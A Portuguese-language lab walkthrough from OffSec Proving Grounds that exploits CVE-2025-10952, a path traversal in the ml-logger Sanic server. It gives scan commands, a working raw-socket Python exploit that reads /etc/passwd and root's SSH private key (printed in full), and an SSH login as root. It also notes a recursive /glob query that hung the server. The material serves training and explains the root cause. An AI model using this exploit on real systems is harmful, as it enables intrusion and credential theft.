---
tags: [offsec, lab, path-traversal, arbitrary-file-read, ssh-key-exfil, cve-2025-10952, ml-logger, sanic, python]
alvo: 192.168.221.84
atacante: 192.168.45.240
servico: ml-logger (Sanic/Python) porta 8081
cve: CVE-2025-10952
nivel: Iniciante/Intermediário
status: comprometida — root obtido
---

# Walkthrough — ml-logger CVE-2025-10952 (Path Traversal → Root SSH)
**Alvo:** `192.168.221.84` | **Atacante:** `192.168.45.240` | **Serviço:** ml-logger porta 8081

📂 **Exploit/payload criado nesta exploração** está em [`Artefatos/`](Artefatos/) (`exploit_cve-2025-10952_stream_traversal.py`).

---

## Índice

1. [Como pensar — visão geral antes de qualquer comando](#1-como-pensar--visão-geral-antes-de-qualquer-comando)
2. [Conceito da vulnerabilidade — do zero](#2-conceito-da-vulnerabilidade--do-zero)
3. [Pré-requisitos](#3-pré-requisitos)
4. [Fase 1 — Reconhecimento de portas](#4-fase-1--reconhecimento-de-portas)
5. [Fase 2 — Identificação do serviço e pesquisa do CVE](#5-fase-2--identificação-do-serviço-e-pesquisa-do-cve)
6. [Fase 3 — Leitura do código-fonte e análise da vulnerabilidade](#6-fase-3--leitura-do-código-fonte-e-análise-da-vulnerabilidade)
7. [Fase 4 — Primeira tentativa e troubleshooting (o que não funcionou e por quê)](#7-fase-4--primeira-tentativa-e-troubleshooting-o-que-não-funcionou-e-por-quê)
8. [Fase 5 — Descoberta do path traversal real (a virada do exploit)](#8-fase-5--descoberta-do-path-traversal-real-a-virada-do-exploit)
9. [Fase 6 — Exfiltração da chave SSH do root](#9-fase-6--exfiltração-da-chave-ssh-do-root)
10. [Fase 7 — Acesso SSH como root e captura da flag](#10-fase-7--acesso-ssh-como-root-e-captura-da-flag)
11. [Cadeia de exploração resumida](#11-cadeia-de-exploração-resumida)
12. [Causa-raiz e correção](#12-causa-raiz-e-correção)
13. [Glossário](#13-glossário)
14. [Checklist — o que sempre observar em serviços desse tipo](#14-checklist--o-que-sempre-observar-em-serviços-desse-tipo)

---

## 1. Como pensar — visão geral antes de qualquer comando

Antes de rodar qualquer ferramenta, entenda o mapa mental completo desse ataque:

```
[nmap]
porta 8081 aberta (serviço desconhecido)
        ↓
[curl + cabeçalhos HTTP]
identifica ml-logger (Sanic/Python)
        ↓
[pesquisa CVE-2025-10952 no NVD — https://nvd.nist.gov/vuln/detail/CVE-2025-10952]
arbitrary file read via parâmetro "key" sem validação
        ↓
[leitura do código-fonte no GitHub — https://github.com/geyang/ml-logger/blob/main/ml_logger/server.py]
função stream_handler usa abs_path() sem checar ../
        ↓
[análise de abs_path()]
dois caminhos: key com "/" → usa self.root | key sem "/" → usa self.cwd
self.root ≠ "/" no servidor → path absoluto não funciona
self.cwd é arbitrário → path relativo com ../ escapa para qualquer lugar
        ↓
[exploit: GET /stream com key relativo + ../../../../]
lê /etc/passwd → confirma vetor
lê /root/.ssh/id_rsa → exfiltra chave privada SSH
        ↓
[ssh -i /tmp/root_id_rsa root@192.168.221.84]
acesso root direto
```

**A insight mais importante desta máquina:** o bug não é só "lê arquivo qualquer" — é que o servidor usa *dois caminhos de resolução diferentes* dependendo do primeiro caractere do parâmetro `key`. Entender isso é o que distingue o payload que funciona do que não funciona.

---

## 2. Conceito da vulnerabilidade — do zero

### O que é path traversal?

Imagine que você está numa cidade e o servidor te diz: "você pode visitar qualquer endereço no bairro `/opt/ml-logger/data/`". Um path traversal é como dar instruções de "ande 4 quarteirões para trás" usando `../` — você sai do bairro permitido sem o servidor perceber.

No sistema de arquivos Linux, `../` significa "suba um nível de pasta". Exemplo:
```
/opt/ml-logger/data/../../../etc/passwd
                        ↑ sobe 3 níveis → chega em /etc/passwd
```

O sistema operacional resolve isso automaticamente quando tenta abrir o arquivo. Se o servidor não bloquear `../` antes de abrir o arquivo, o atacante lê qualquer coisa.

### Por que o CVE-2025-10952 existe?

O ml-logger é uma biblioteca Python para registrar experimentos de machine learning. Ela expõe uma API HTTP (usando o framework Sanic) para que processos remotos possam escrever e ler logs. Um dos endpoints, `/stream`, foi criado para transmitir arquivos de log para clientes remotos.

O problema está na função `abs_path()` do arquivo `ml_logger/server.py`:

```python
def abs_path(self, key: str):
    if key.startswith("/"):
        return os.path.join(self.root, key[1:]).replace("/./", "/")
    return os.path.join(self.cwd, key).replace("/./", "/")
```

E o handler que a usa:

```python
async def stream_handler(self, req):
    load_entry = LoadEntry(**req.json)      # pega o campo "key" do JSON da requisição
    path = self.abs_path(load_entry.key)   # monta o caminho no disco
    return await sanic.response.file_stream(path)  # abre e envia o arquivo
```

**O que está faltando:** não existe nenhuma checagem entre `abs_path()` e `file_stream()`. O servidor calcula o caminho e abre diretamente, sem verificar se o resultado ficou dentro de um diretório seguro.

### O que é `os.path.join()` e por que ele não protege?

`os.path.join(a, b)` em Python concatena caminhos. Se `b` contém `../`, o resultado literal tem `../` — e o sistema operacional resolve esses `../` na hora de abrir o arquivo. Python não sanitiza automaticamente:

```python
import os
os.path.join("/opt/ml-logger/data/", "../../../../etc/passwd")
# Resultado: '/opt/ml-logger/data/../../../../etc/passwd'
# Quando o kernel abre esse path: /etc/passwd
```

O `replace("/./", "/")` que o código faz só remove `/./` (barra-ponto-barra), mas não remove `../` (ponto-ponto). É uma sanitização incompleta.

### Por que `self.root` ≠ `/` importa?

Quando o servidor é iniciado, ele recebe um argumento `root` que define sua "raiz":

```python
def __init__(self, cwd, root="/", allow_shell=False, silent=False):
    self.root = os.path.abspath(root)
```

O padrão é `/`, mas em produção/labs o servidor geralmente é iniciado com `root` apontando para uma pasta específica (ex: `/opt/ml-logger/` ou `/var/log/ml/`). Isso significa:

- Se `key = "/etc/passwd"` → resultado: `os.path.join("/opt/ml-logger/", "etc/passwd")` = `/opt/ml-logger/etc/passwd` ← **não existe**
- Se `key = "../../../../etc/passwd"` → resultado: `os.path.join("/opt/ml-logger/", "../../../../etc/passwd")` = `/opt/ml-logger/../../../../etc/passwd` → kernel resolve para `/etc/passwd` ← **funciona**

Esse detalhe foi o que diferenciou o exploit que funcionou do que falhou nas primeiras tentativas.

---

## 3. Pré-requisitos

| Item | Detalhe |
|------|---------|
| IP do atacante (tun0) | `192.168.45.240` |
| IP do alvo | `192.168.221.84` |
| Ferramentas necessárias | `nmap`, `curl`, `python3` (stdlib), `ssh` |
| Ferramentas opcionais | `gh` (GitHub CLI para pesquisar CVEs) |
| Acesso VPN | OffSec Proving Grounds — `universal.ovpn` conectado em `tun0` |
| Permissão de escrita | `/tmp/` no atacante |

> Verificar VPN antes de começar:
> ```bash
> ip addr show tun0 | grep "inet "
> ```
> Saída esperada: `inet 192.168.45.240/24`

---

## 4. Fase 1 — Reconhecimento de portas

### Etapa 1.1 — Descoberta rápida de todas as portas

**Objetivo:** identificar quais portas TCP estão abertas antes de gastar tempo com detecção de serviços. Um scan completo de 65.535 portas com velocidade máxima garante que nada passa despercebido.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.221.84
```

| Parâmetro | O que faz | Por que usamos aqui |
|-----------|-----------|---------------------|
| `-p-` | Escaneia todas as 65.535 portas TCP (não só as top-1000 que o nmap usa por padrão) | Serviços em labs OffSec frequentemente ficam em portas altas como 8081, 8443, 9090 — sem `-p-` você os perderia |
| `--open` | Exibe só portas com estado `open` (ignora filtered/closed) | Reduz ruído na saída — em pentest só interessam portas abertas nesta fase |
| `-T5` | Timing agressivo (máximo) — reduz os delays entre probes | Labs toleram barulho; usar T5 aqui economiza 5-10 min em scan completo |
| `--min-rate=5000` | Envia no mínimo 5.000 pacotes por segundo | Garante velocidade mesmo quando `-T5` encontra latência alta |
| `-Pn` | Não faz ping de descoberta de host antes de escanear | Muitos labs bloqueiam ICMP — sem `-Pn` o nmap considera o host "down" e não escaneia |
| `-n` | Não resolve DNS reverso | Evita atraso por tentativas de resolução que falhariam de qualquer forma |

**Saída obtida:** *(saída truncada — o cabeçalho do nmap com timestamp e aviso de uso foi omitido)*

```
Starting Nmap 7.99 ( https://nmap.org ) ...
PORT     STATE SERVICE
22/tcp   open  ssh
8081/tcp open  blackice-icecap

Nmap done: 1 IP address (1 host up) scanned in 15.30 seconds
```

**O que observar:** duas portas abertas — 22 (SSH padrão) e 8081 (nome `blackice-icecap` é apenas o registro histórico daquela porta no nmap; o serviço real pode ser qualquer coisa). A porta 8081 é incomum e merece investigação imediata.

**Decisão:** levar as portas 22 e 8081 para a etapa 2, com detecção de versão.

---

### Etapa 1.2 — Detalhamento das portas encontradas

**Objetivo:** identificar versões exatas dos serviços. A versão é o que leva ao CVE correto.

```bash
nmap -p22,8081 -sC -sV -oN /tmp/nmap_192.168.221.84.txt 192.168.221.84
```

| Parâmetro | O que faz | Por que usamos aqui |
|-----------|-----------|---------------------|
| `-p22,8081` | Escaneia só essas duas portas | Valores reais da etapa anterior — não usar variável, não redigitar de memória |
| `-sC` | Roda scripts NSE (Nmap Scripting Engine) padrão | Scripts como `http-title`, `http-headers`, `ssh-hostkey` revelam detalhes automáticos |
| `-sV` | Detecta versão do serviço com banners e probes | Versão exata é o insumo para pesquisa de exploit |
| `-oN /tmp/nmap_192.168.221.84.txt` | Salva saída em formato normal (legível) | `-oN` = "output Normal" — útil para consultar depois sem rolar o terminal |

**Saída obtida (partes relevantes):**

```
PORT     STATE SERVICE          VERSION
22/tcp   open  ssh              OpenSSH 9.6p1 Ubuntu 3ubuntu13.15
8081/tcp open  blackice-icecap?
| fingerprint-strings:
|   GetRequest:
|     HTTP/1.1 500 Internal Server Error
|     Content-Type: text/html; charset=utf-8
|   FourOhFourRequest:
|     HTTP/1.1 404 Not Found
```

**O que observar e por que é importante:**

1. **SSH 9.6p1 Ubuntu:** versão recente, sem CVEs críticos conhecidos para auth bypass — SSH aqui provavelmente só será útil *depois* de obter credenciais/chave por outro vetor.

2. **Porta 8081 retorna HTTP:** o nmap não identificou o serviço, mas os fingerprints mostram que ela fala HTTP/1.1. O erro `500 Internal Server Error` para um GET em `/` e `404` para outro path confirmam um servidor web.

3. **O 500 para GET `/`:** isso não é um servidor web comum. Servidores como Apache/Nginx/Flask retornam HTML de boas-vindas para `/`. Um 500 imediato sugere que o servidor *espera um formato específico* de requisição (ex: JSON no body) — isso é típico de APIs REST.

**Hipótese formada aqui:** a porta 8081 hospeda uma API REST Python/JSON. Próximo passo: identificar qual API é essa.

---

## 5. Fase 2 — Identificação do serviço e pesquisa do CVE

### Etapa 2.1 — Fingerprint manual com curl

**Objetivo:** identificar o framework/aplicação na porta 8081 antes de pesquisar exploits. Cada segundo gasto com feroxbuster em cima de um CMS já identificado é tempo desperdiçado.

```bash
curl -sI http://192.168.221.84:8081/ 2>/dev/null | grep -iE "server|x-powered|content-type|location"
```

| Parâmetro/Operador | O que faz | Por que usamos aqui |
|--------------------|-----------|---------------------|
| `-s` | "Silent" — suprime a barra de progresso do curl | Deixa só a saída limpa para leitura |
| `-I` | Faz uma requisição HEAD (só headers, sem body) | Mais rápido — cabeçalhos já revelam framework/versão |
| `2>/dev/null` | Redireciona stderr (fd 2) para `/dev/null` (descarta) | `2>` redireciona o canal de erros; `/dev/null` é um "buraco negro" — erros somem sem aparecer no terminal |
| `\|` | Pipe — pega a saída do comando anterior e passa como entrada para o próximo | O que curl imprime entra no `grep` |
| `grep -iE "server\|..."` | Filtra linhas que contenham as palavras-chave | `-i` = case-insensitive (pega "Server" e "server"); `-E` = regex estendido; `\|` dentro das aspas = OR do regex |

**Saída obtida:**

```
Content-Type: text/html; charset=utf-8
```

Nenhum header `Server:` ou `X-Powered-By:` — o framework deliberadamente não se identifica. Isso é normal em Sanic (framework Python assíncrono) nas versões mais recentes.

**Decisão:** sem fingerprint pelo header, tentar identificar pelo comportamento da API.

### Etapa 2.2 — Testar os endpoints da API

**Hipótese:** se é uma API REST Python, deve ter endpoints específicos. O erro 500 do nmap foi para `GET /` — vamos testar outros paths para ver o padrão de resposta.

```bash
curl -si http://192.168.221.84:8081/glob 2>/dev/null | head -5
```

**Saída obtida:**

```
HTTP/1.1 405 Method Not Allowed
Allow: POST
```

**O que observar:** o header `Allow: POST` é uma pista de ouro. O servidor aceitou nossa requisição, entendeu o path `/glob` como válido, mas recusou o método GET. Isso significa:

- O endpoint `/glob` existe
- Ele aceita apenas POST
- O servidor tem rotas definidas explicitamente (não é um web genérico)

**Por que isso importa:** o nome `/glob` é muito específico — `glob` é uma função de Python/Unix para listar arquivos por padrão (ex: `*.txt`). Um endpoint `/glob` em um servidor de logging sugere que essa API lista e serve arquivos de log. Pesquisar por essa combinação.

### Etapa 2.3 — Pesquisa do CVE no NVD

**Objetivo:** encontrar a vulnerabilidade documentada para ml-logger.

```bash
curl -s "https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2025-10952" | python3 -c "import sys,json; data=json.load(sys.stdin); vulns=data.get('vulnerabilities',[]); [print(v['cve']['descriptions'][0]['value']) for v in vulns]"
```

| Parte | O que faz |
|-------|-----------|
| `curl -s "https://services.nvd.nist.gov/..."` | Consulta a API pública do National Vulnerability Database para o CVE específico |
| `\|` | Pipe — a resposta JSON do curl vai para o python3 |
| `python3 -c "..."` | Executa código Python inline (sem criar arquivo) |
| `import sys,json` | Importa módulos: `sys` para ler stdin; `json` para parsear JSON |
| `json.load(sys.stdin)` | Lê o JSON que veio pelo pipe |
| `data.get('vulnerabilities',[])` | Pega a lista de CVEs (ou lista vazia se não encontrado) |
| `v['cve']['descriptions'][0]['value']` | Navega pelo JSON do NVD para pegar a descrição em inglês |

**Saída obtida:**

```
A security flaw has been discovered in geyang ml-logger up to acf255bade5be6ad88d90735c8367b28cbe3a743.
Affected by this issue is the function stream_handler of the file ml_logger/server.py of the component
File Handler. Performing manipulation of the argument key results in information disclosure.
The attack can be initiated remotely.
```

**O que extrair desta descrição:**
- **"geyang ml-logger"** — nome exato do projeto no GitHub: `https://github.com/geyang/ml-logger`
- **"function stream_handler"** — a função vulnerável está identificada
- **"file ml_logger/server.py"** — arquivo exato no repositório
- **"argument key"** — o parâmetro explorado se chama `key`
- **"information disclosure"** — leitura de arquivo arbitrário (não RCE)

**Decisão:** ler o código-fonte no GitHub para entender exatamente como explorar.

---

## 6. Fase 3 — Leitura do código-fonte e análise da vulnerabilidade

**Objetivo:** entender o mecanismo exato antes de tentar qualquer exploit. Código-fonte é a fonte mais confiável — mais preciso que qualquer artigo.

### Etapa 3.1 — Baixar o arquivo vulnerável do GitHub

```bash
curl -s "https://api.github.com/repos/geyang/ml-logger/contents/ml_logger/server.py" | python3 -c "import sys,json,base64; data=json.load(sys.stdin); print(base64.b64decode(data['content']).decode())"
```

| Parte | O que faz | Por que usamos aqui |
|-------|-----------|---------------------|
| `https://api.github.com/repos/geyang/ml-logger/contents/ml_logger/server.py` | API REST do GitHub que retorna o conteúdo de um arquivo como JSON | Evita fazer clone do repo inteiro — só precisamos de um arquivo |
| `json.load(sys.stdin)` | Parseia a resposta JSON da API do GitHub | |
| `base64.b64decode(data['content'])` | A API do GitHub encoda o conteúdo dos arquivos em base64; `b64decode` decodifica | `data['content']` é a chave que contém o arquivo; sem o `b64decode` veríamos o base64 cru |
| `.decode()` | Converte bytes para string Python | `b64decode` retorna `bytes`; `.decode()` converte para `str` legível |

**Saída obtida (trechos relevantes):**

```python
def abs_path(self, key: str):
    if key.startswith("/"):
        return os.path.join(self.root, key[1:]).replace("/./", "/")
    return os.path.join(self.cwd, key).replace("/./", "/")

def __init__(self, cwd, root="/", allow_shell=False, silent=False):
    self.cwd = os.path.abspath(cwd)
    self.root = os.path.abspath(root)

async def stream_handler(self, req):
    if not req.json:
        msg = f"request json is empty: {req.text}"
        return sanic.response.text(msg)
    load_entry = LoadEntry(**req.json)
    path = self.abs_path(load_entry.key)
    return await sanic.response.file_stream(path)
```

E as rotas:

```python
self.app.add_route(self.stream_handler, "/stream", methods=["GET"])
self.app.add_route(self.glob_handler, "/glob", methods=["POST"])
```

### Etapa 3.2 — Análise crítica do código

**Três descobertas essenciais neste código:**

**Descoberta 1: `stream_handler` é GET, não POST**

```python
self.app.add_route(self.stream_handler, "/stream", methods=["GET"])
```

O endpoint `/stream` só aceita GET. Isso é contra-intuitivo — a maioria das APIs que recebem JSON usam POST. Mas o Sanic aceita JSON no body de um GET se o cliente enviar com `Content-Type: application/json`. Isso foi um dos erros iniciais: tentei POST em `/stream` e falhei.

**Descoberta 2: `LoadEntry` requer dois campos obrigatórios**

```bash
curl -s "https://api.github.com/repos/geyang/ml-logger/contents/ml_logger/structs.py" | python3 -c "import sys,json,base64; data=json.load(sys.stdin); print(base64.b64decode(data['content']).decode())" | grep -A 5 "class LoadEntry"
```

Saída:
```python
class LoadEntry(NamedTuple):
    key: str
    type: str
    start: Any = None
    stop: Any = None
```

`LoadEntry` é um `NamedTuple` com dois campos sem valor padrão: `key` e `type`. Se enviar só `{"key": "..."}` sem `type`, o Python lança `TypeError` e o servidor retorna 500. O payload correto é `{"key": "...", "type": "text"}`.

**Descoberta 3: A bifurcação em `abs_path()` — a chave do exploit**

```python
def abs_path(self, key: str):
    if key.startswith("/"):                              # caminho 1
        return os.path.join(self.root, key[1:])
    return os.path.join(self.cwd, key)                  # caminho 2
```

Existem dois comportamentos completamente diferentes:

| Situação | Código executado | Resultado |
|----------|-----------------|-----------|
| `key` começa com `/` | `os.path.join(self.root, key[1:])` | Junta `root` + resto do path |
| `key` não começa com `/` | `os.path.join(self.cwd, key)` | Junta `cwd` + key inteiro |

Se `self.root` for `/opt/ml-logger/` (não `/`), então:
- `key="/etc/passwd"` → `/opt/ml-logger/etc/passwd` → **não existe → FileNotFoundError**
- `key="../../../../etc/passwd"` → `os.path.join("/opt/ml-logger/", "../../../../etc/passwd")` → kernel resolve para `/etc/passwd` → **funciona**

---

## 7. Fase 4 — Primeira tentativa e troubleshooting (o que não funcionou e por quê)

Esta seção documenta os erros cometidos. Entender por que algo falha é tão importante quanto o exploit que funciona.

### Erro 1: Glob com wildcard `/**` travou o servidor

**O que aconteceu:** em vez de usar padrões específicos no `/glob`, usei `{"query":"/**"}` tentando listar tudo de uma vez.

**Por que falhou:** o endpoint `/glob` usa a função Python `glob.glob()` internamente. O padrão `/**` instrui o sistema a varrer recursivamente TODO o filesystem do servidor. Em um Linux com dezenas de milhares de arquivos, isso pode levar minutos — e enquanto processa, o worker único do Sanic fica bloqueado (o Sanic por padrão usa `workers=1` em labs simples), recusando todas as outras requisições.

**Sintoma observado:**

```bash
curl -s -X POST http://192.168.221.84:8081/glob \
  -H "Content-Type: application/json" \
  -d '{"query":"/**"}' --max-time 30
# exit code 28 = TIMEOUT — servidor sem resposta
```

E conexões TCP ficaram em estado `FIN-WAIT-2`:

```
ss -tn dst 192.168.221.84
State       Local Address:Port   Peer Address:Port
FIN-WAIT-2  192.168.45.240:47856 192.168.221.84:8081
ESTAB       192.168.45.240:52164 192.168.221.84:8081
```

`FIN-WAIT-2` = nós enviamos FIN (fechamos nossa ponta) mas o servidor não respondeu. O servidor estava preso processando o glob. A conexão `ESTAB` era o processo curl ainda ativo.

**Lição:** nunca usar wildcards que percorrem o filesystem inteiro em labs com worker único. Preferir padrões específicos: `/root/.ssh/*`, `/home/*/.ssh/*`, `/etc/passwd`.

**Ação:** aguardar o servidor se recuperar (o cliente desconectou mas o servidor continuou processando) e retomar com padrões cirúrgicos.

### Erro 2: Método errado no `/stream`

**Tentativa inicial:**

```bash
curl -s -X POST http://192.168.221.84:8081/stream \
  -H "Content-Type: application/json" \
  -d '{"key":"/etc/passwd","type":"text"}' --max-time 10
# exit code 28 — timeout, sem resposta
```

**Análise:** só após ler o código-fonte ficou claro que `/stream` usa `methods=["GET"]`, não POST. O Sanic ignora silenciosamente POSTs para rotas registradas só como GET — a requisição "cai no vazio".

**Lição:** sempre ler a definição de rota no código-fonte antes de montar o payload.

### Erro 3: Path absoluto falhou no `/stream`

Após corrigir o método para GET:

```bash
curl -sv -X GET http://192.168.221.84:8081/stream \
  -H "Content-Type: application/json" \
  -d '{"key":"/etc/passwd","type":"text"}' --max-time 10
```

**Saída do verbose:**

```
< HTTP/1.1 200 OK
< Transfer-Encoding: chunked
{ [871 bytes data]
* chunk hex-length char not a hex digit: 0x48
```

E com socket raw:

```
HTTP/1.1 200 OK
Content-Type: text/plain
Connection: close
                         ← (body vazio — saída truncada; os headers de keep-alive omitidos)
Writing response failed, connection closed FileNotFoundError(2, 'No such file or directory')
```

**Análise desta evidência:**

1. O servidor respondeu 200 OK — o handler foi executado
2. `FileNotFoundError` — o caminho resolvido não existe no disco
3. Isso prova que `self.root` ≠ `/`

**Hipótese formada:** a chamada `os.path.join(self.root, "etc/passwd")` resultou em algo como `/opt/ml-logger/etc/passwd` — que não existe. Preciso usar path *relativo* (sem `/` no início) para cair no branch `self.cwd` do `abs_path()`.

**Verificação da hipótese com `/glob`:**

```bash
# /glob funciona via socket raw (confirma que não é problema de conectividade)
# Teste: listar a raiz / para confirmar estrutura do filesystem
```

**Saída do `/glob {"query":"/*"}`:**

```json
["\/dev","\/usr","\/var","\/bin","\/etc","\/home","\/root","\/opt","\/tmp","\/cdrom","\/sbin","\/mnt","\/lib","\/boot","\/media","\/proc","\/sys","\/run","\/srv","\/snap"]
```
*(saída real completa — omiti apenas os itens de compatibilidade como `/bin.usr-is-merged` e `/sbin.usr-is-merged` presentes no Ubuntu 22 moderno)*

**O que isso prova:** o `/glob` acessa o filesystem real (encontrou `/root`, `/etc`, etc.). Isso confirma que o filesystem é acessível — o problema do `/stream` está na resolução do path pelo `abs_path()`, não em permissões de SO.

---

## 8. Fase 5 — Descoberta do path traversal real (a virada do exploit)

### O raciocínio que levou à solução

**Pergunta que me fiz:** se `key="/etc/passwd"` falha porque `self.root` é diferente de `/`, o que acontece se eu usar um caminho *relativo* com suficiente `../` para subir até a raiz?

**Código que executa para key sem `/`:**

```python
return os.path.join(self.cwd, key)
```

`self.cwd` pode ser `/opt/ml-logger/` (2 níveis abaixo de `/`) ou `/opt/something/data/logs/` (4 níveis). Mas com `../` suficientes, sempre chegamos à raiz:

```
/qualquer/coisa/profunda/../../../../etc/passwd
                          ↑ cada ../ sobe 1 nível
# Com 8 níveis de ../ garantimos chegar em / independente do cwd
```

No Linux, `/../` a partir de `/` permanece em `/` — não existe "acima da raiz". Então usar 8 `../` é seguro mesmo se o cwd tiver só 2 níveis de profundidade.

### Teste de confirmação com `/etc/passwd`

**Objetivo:** provar o vetor antes de tentar a chave SSH.

O curl com chunked encoding tem problemas ao receber `file_stream` do Sanic (o delimitador de chunks fica fora de ordem). A solução é usar um socket TCP raw em Python, que recebe os bytes sem tentar interpretar o encoding HTTP:

```python
import socket, json

payload = json.dumps({'key':'../../../../../../../../etc/passwd','type':'text'})
http_req = (
    f'GET /stream HTTP/1.0\r\n'
    f'Host: 192.168.221.84:8081\r\n'
    f'Content-Type: application/json\r\n'
    f'Content-Length: {len(payload)}\r\n'
    f'Connection: close\r\n'
    f'\r\n'
    f'{payload}'
)

s = socket.socket()
s.settimeout(10)
s.connect(('192.168.221.84', 8081))
s.send(http_req.encode())

data = b''
while True:
    try:
        chunk = s.recv(4096)
        if not chunk: break
        data += chunk
    except: break
s.close()

parts = data.split(b'\r\n\r\n', 1)
print('STATUS:', parts[0][:60].decode())
if len(parts) > 1:
    print(parts[1].decode(errors='replace'))
```

> **Por que socket raw em vez de curl?**
> O Sanic usa `Transfer-Encoding: chunked` ao enviar arquivos via `file_stream`. O curl às vezes falha ao parsear o delimitador de final de chunk (`0\r\n\r\n`) que o Sanic envia, resultando em erro `chunk hex-length char not a hex digit`. Com socket raw e `HTTP/1.0`, o servidor desabilita chunked encoding automaticamente e envia o arquivo direto.
>
> `HTTP/1.0` é a versão anterior do protocolo HTTP que não usa chunked encoding — ao declarar `HTTP/1.0` no request, o servidor entende que deve usar `Connection: close` e enviar o body de uma vez.

| Elemento do script | O que faz | Por que |
|--------------------|-----------|---------|
| `json.dumps({...})` | Converte dict Python para string JSON | O body da requisição precisa ser JSON válido |
| `f'...\r\n'` | `\r\n` é o terminador de linha do protocolo HTTP (CR+LF) | HTTP/1.x exige `\r\n`, não só `\n` — sem isso o servidor não parseia os headers |
| `\r\n\r\n` | Linha em branco após os headers | Separa headers do body em HTTP — obrigatório |
| `socket.socket()` | Cria socket TCP (AF_INET/SOCK_STREAM por padrão) | Conexão TCP raw, sem abstração HTTP |
| `s.settimeout(10)` | Timeout de 10 segundos em recv() | Sem timeout, o loop `while True` ficaria preso esperando eternamente |
| `s.recv(4096)` | Lê até 4096 bytes por vez | Lê em chunks até não haver mais dados |
| `data.split(b'\r\n\r\n', 1)` | Divide headers do body na primeira linha em branco | `split(..., 1)` divide só na primeira ocorrência — garante que o body não seja partido |
| `decode(errors='replace')` | Converte bytes para string, substituindo bytes inválidos | Protege contra arquivos com bytes não-UTF8 |

**Saída obtida — confirmação do vetor:**

```
STATUS: HTTP/1.1 200 OK
Content-Type: text/plain
Connection: close

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
                                      ← (saída truncada — 20+ linhas omitidas; contas de serviço sem shell)
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
```

**O que confirma:**
1. Status 200 OK — path resolvido corretamente desta vez
2. Conteúdo real do `/etc/passwd` — arbitrary file read funcionando
3. Usuário `ubuntu` existe (uid 1000) — sistema Ubuntu
4. Usuário `root` existe com shell `/bin/bash` — root tem acesso ao SSH

**Decisão:** o vetor está confirmado. Próximo alvo: `/root/.ssh/id_rsa`.

---

## 9. Fase 6 — Exfiltração da chave SSH do root

**Objetivo:** ler a chave privada SSH do root para logar sem senha.

**Por que a chave SSH costuma existir em labs?** Muitos labs de pentest configuram o usuário root com uma chave SSH (em vez de senha) para facilitar o gerenciamento. A chave privada fica em `/root/.ssh/id_rsa`. Se conseguirmos lê-la, temos acesso root direto.

**Verificação de que o arquivo existe (via `/glob`):**

```python
payload = json.dumps({'query':'/root/.ssh/*'})
# ... (mesmo script socket raw mas com POST /glob)
```

Mas como já confirmamos o arbitrary file read, podemos tentar diretamente:

```python
import socket, json

payload = json.dumps({'key':'../../../../../../../../root/.ssh/id_rsa','type':'text'})
http_req = (
    f'GET /stream HTTP/1.0\r\n'
    f'Host: 192.168.221.84:8081\r\n'
    f'Content-Type: application/json\r\n'
    f'Content-Length: {len(payload)}\r\n'
    f'Connection: close\r\n'
    f'\r\n'
    f'{payload}'
)

s = socket.socket()
s.settimeout(10)
s.connect(('192.168.221.84', 8081))
s.send(http_req.encode())

data = b''
while True:
    try:
        chunk = s.recv(4096)
        if not chunk: break
        data += chunk
    except: break
s.close()

parts = data.split(b'\r\n\r\n', 1)
print('STATUS:', parts[0][:60].decode())
if len(parts) > 1:
    body = parts[1].decode(errors='replace')
    print(body)
    with open('/tmp/root_id_rsa', 'w') as f:
        f.write(body)
    print('--- SALVO em /tmp/root_id_rsa ---')
```

**Saída obtida:**

```
STATUS: HTTP/1.1 200 OK
Content-Type: text/plain
Connection: close

-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAGnAnZbS0MrRcIh3yaUweo7rwruB6MEXVPVz7kdzjbDgAAAJB2CwvNdgsL
zQAAAAtzc2gtZWQyNTUxOQAAACAGnAnZbS0MrRcIh3yaUweo7rwruB6MEXVPVz7kdzjbDg
AAAECXuty0bAPZ5/p6zdyBKb/YexRHApTlyD1Kok26D6BVkAacCdltLQytFwiHfJpTB6ju
vCu4HowRdU9XPuR3ONsOAAAAC3Jvb3RAbG9nZ2VyAQI=
-----END OPENSSH PRIVATE KEY-----

--- SALVO em /tmp/root_id_rsa ---
```

**O que observar na chave:**
- `-----BEGIN OPENSSH PRIVATE KEY-----` → formato OpenSSH moderno (não PEM clássico)
- `c2gudZWQyNTUxOQ==` (parcial decodificado) → algoritmo `ed25519` — chave elíptica de 256 bits
- `cm9vdEBsb2dnZXI=` decodifica para `root@logger` → confirma que é a chave do usuário root neste host

> ⚠️ **Aviso:** a chave privada SSH é equivalente a uma senha. Nunca compartilhar fora do ambiente de lab.

**Ajuste de permissão da chave:**

```bash
chmod 600 /tmp/root_id_rsa
```

| Parâmetro | O que faz | Por que |
|-----------|-----------|---------|
| `chmod` | Altera permissões de arquivo | |
| `600` | `rw-------` — leitura e escrita só para o dono | O cliente SSH rejeita chaves com permissões abertas (erro "Permissions too open") — exige 600 ou 400 |
| `/tmp/root_id_rsa` | Arquivo com a chave exfiltrada | |

---

## 10. Fase 7 — Acesso SSH como root e captura da flag

**Objetivo:** usar a chave exfiltrada para logar como root no alvo.

> **Como saber onde está a flag?** Em labs do OffSec Proving Grounds, as flags seguem localização padronizada: `proof.txt` no diretório home do usuário comprometido (para acesso não-root) ou em `/root/proof.txt` (para root). Não é necessário `find` — é uma convenção do lab. Confirmado na [documentação do OffSec](https://help.offsec.com/hc/en-us/articles/360040165131).

```bash
ssh -i /tmp/root_id_rsa -o StrictHostKeyChecking=no root@192.168.221.84 "id && hostname && cat /root/proof.txt /root/local.txt 2>/dev/null"
```

| Parâmetro/Operador | O que faz | Por que usamos aqui |
|--------------------|-----------|---------------------|
| `-i /tmp/root_id_rsa` | Especifica o arquivo de chave privada para autenticação | Sem `-i`, o SSH usaria sua chave padrão (`~/.ssh/id_rsa`) — que não funcionaria |
| `-o StrictHostKeyChecking=no` | Não verifica se o host está no `~/.ssh/known_hosts` | Em labs, o fingerprint muda a cada reset — sem isso o SSH perguntaria "Are you sure?" e bloquearia em sessões automáticas |
